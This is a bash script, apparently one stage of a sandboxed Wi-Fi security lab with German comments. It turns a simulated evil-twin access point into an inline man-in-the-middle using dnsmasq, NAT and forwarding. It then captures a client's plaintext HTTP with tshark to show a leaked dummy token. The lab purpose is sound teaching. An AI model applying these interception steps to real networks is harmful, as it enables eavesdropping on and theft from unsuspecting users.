#!/usr/bin/env bash
# STAGE 7 — MITM-Demo: Client haengt per WPA2 am Rogue -> Angreifer sieht Traffic
#
# Voraussetzung: 03_baseline_sae.sh + 04_downgrade.sh sind gelaufen, der Client
# haengt per WPA2 am Rogue-AP (Kanal 6). Dieses Skript baut die Datenebene auf:
#
#   [ Client wcli ] --WPA2--> [ Rogue wrogue = MITM ] --NAT--> [ Fake-Server ]
#     10.0.0.50               10.0.0.1 / 192.168.100.1          192.168.100.2
#
# Der Rogue-Host (ns_rogue) sitzt inline -> er kann JEDES Paket des Clients
# mitlesen. Bei HTTP im Klartext; bei HTTPS nur Metadaten (das ist der Lerneffekt).
#
# ALLES bleibt in hwsim/Namespaces -> kein echtes Funk, kein echtes Internet.
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 7 — MITM: attacker inline once client is on WPA2"

NS_SRV="ns_server"
CLI_MAC=$(mac_in_ns "$NS_CLI" "$IF_CLI")
ROGUE_BSSID=$(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")

# --- Vorbedingung: Client muss per WPA2 am Rogue haengen --------------------
bssid_now=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
km_now=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^key_mgmt=//p')
if [[ "${bssid_now,,}" != "${ROGUE_BSSID,,}" ]]; then
  echo "[!] Client is not associated to the rogue AP (bssid=$bssid_now, km=$km_now)."
  echo "    -> Run 'sudo ./04_downgrade.sh' first, then this stage."
  exit 1
fi
echo "[+] Client is on WPA2 at the rogue (bssid=$bssid_now, key_mgmt=$km_now)."
echo

# --- Fake "Internet": eigener Server-Namespace + veth zum Rogue ------------
echo "[*] Building fake upstream (server namespace) ..."
ip netns add "$NS_SRV" 2>/dev/null || true
ip -n "$NS_SRV" link set lo up 2>/dev/null || true

# veth-Paar: WAN-Seite Rogue <-> Server
ip netns exec "$NS_ROGUE" ip link del veth-wan 2>/dev/null || true
ip link add veth-wan netns "$NS_ROGUE" type veth peer name veth-srv netns "$NS_SRV"
ip netns exec "$NS_ROGUE" ip addr add 192.168.100.1/24 dev veth-wan
ip netns exec "$NS_ROGUE" ip link set veth-wan up
ip netns exec "$NS_SRV"   ip addr add 192.168.100.2/24 dev veth-srv
ip netns exec "$NS_SRV"   ip link set veth-srv up
ip netns exec "$NS_SRV"   ip route add default via 192.168.100.1

# --- LAN-Seite: wrogue bekommt IP, DHCP fuer den Client via dnsmasq --------
echo "[*] Giving the rogue AP a LAN IP + DHCP (dnsmasq) ..."
ip netns exec "$NS_ROGUE" ip addr add 10.0.0.1/24 dev "$IF_ROGUE" 2>/dev/null || true
ip netns exec "$NS_ROGUE" ip link set "$IF_ROGUE" up

ip netns exec "$NS_ROGUE" pkill dnsmasq 2>/dev/null || true
ip netns exec "$NS_ROGUE" dnsmasq \
    --interface="$IF_ROGUE" --bind-interfaces \
    --dhcp-range=10.0.0.50,10.0.0.100,255.255.255.0,12h \
    --dhcp-option=3,10.0.0.1 --dhcp-option=6,10.0.0.1 \
    --address=/demo.local/192.168.100.2 \
    --log-facility="$RUN_DIR/dnsmasq_rogue.log" \
    --pid-file="$RUN_DIR/dnsmasq_rogue.pid"

# --- Rogue routet + NAT: der klassische MITM-Durchlass ---------------------
echo "[*] Enabling IP forwarding + NAT on the rogue (attacker is now inline) ..."
ip netns exec "$NS_ROGUE" sysctl -q -w net.ipv4.ip_forward=1
ip netns exec "$NS_ROGUE" iptables -t nat -F 2>/dev/null || true
ip netns exec "$NS_ROGUE" iptables -t nat -A POSTROUTING -o veth-wan -j MASQUERADE

# --- Fake-Webserver im Server-Namespace ------------------------------------
echo "[*] Starting a demo HTTP server (plaintext) in the server namespace ..."
mkdir -p "$RUN_DIR/www"
echo "<h1>SECRET-LAB-PAGE token=12345</h1>" > "$RUN_DIR/www/index.html"
ip netns exec "$NS_SRV" bash -c "cd '$RUN_DIR/www' && python3 -m http.server 80 \
    >'$RUN_DIR/httpsrv.log' 2>&1 &"
sleep 1

# --- Client holt sich eine IP per DHCP -------------------------------------
echo "[*] Client requests a DHCP lease on $IF_CLI ..."
ip netns exec "$NS_CLI" pkill -f "dhclient.*$IF_CLI" 2>/dev/null || true
if have dhclient; then
  ip netns exec "$NS_CLI" dhclient -v "$IF_CLI" >/dev/null 2>&1 || true
elif have udhcpc; then
  ip netns exec "$NS_CLI" udhcpc -i "$IF_CLI" -q >/dev/null 2>&1 || true
else
  echo "[!] No DHCP client (dhclient/udhcpc). Setting a static IP instead ..."
  ip netns exec "$NS_CLI" ip addr add 10.0.0.50/24 dev "$IF_CLI"
  ip netns exec "$NS_CLI" ip route add default via 10.0.0.1
fi
sleep 2
cli_ip=$(ip netns exec "$NS_CLI" ip -4 -o addr show "$IF_CLI" 2>/dev/null | awk '{print $4}')
echo "    Client IP: ${cli_ip:-<none>}"
echo

# --- Der MITM-Beweis: auf wrogue mitschneiden, waehrend Client surft --------
echo "[*] Starting capture ON THE ROGUE ($IF_ROGUE) — this is the MITM vantage point ..."
ip netns exec "$NS_ROGUE" tshark -i "$IF_ROGUE" -w "$RUN_DIR/mitm_rogue.pcapng" -q >/dev/null 2>&1 &
MITM_PID=$!
sleep 1

echo "[*] Client fetches http://demo.local/ (plaintext) through the attacker ..."
ip netns exec "$NS_CLI" bash -c "curl -s http://demo.local/ || curl -s http://192.168.100.2/" \
    | sed 's/^/    CLIENT SEES: /'
sleep 2
kill "$MITM_PID" 2>/dev/null || true
echo

echo "-----------------------------------------------------------------------------------"
echo "[+] MITM proof — what the attacker captured on the rogue:"
n=$(ip netns exec "$NS_ROGUE" tshark -r "$RUN_DIR/mitm_rogue.pcapng" -Y 'http' 2>/dev/null | wc -l)
echo "    HTTP frames seen by the attacker: $n"
echo "    Leaked plaintext (HTTP payload the attacker can read):"
ip netns exec "$NS_ROGUE" tshark -r "$RUN_DIR/mitm_rogue.pcapng" \
    -Y 'http.response' -T fields -e http.file_data 2>/dev/null \
    | tr -d '\0' | grep -i token | sed 's/^/      /' || true
echo "-----------------------------------------------------------------------------------"
echo
echo "[i] Teaching point: on WPA2 at the evil twin the attacker sits INLINE and reads"
echo "    plaintext (HTTP). With HTTPS only metadata (SNI/IP/size) leaks -> that is why"
echo "    transport encryption is the second line of defense after the Wi-Fi layer."
echo
echo "    Cleanup of this stage: sudo ./07b_mitm_teardown.sh   (or full 99_teardown.sh)"
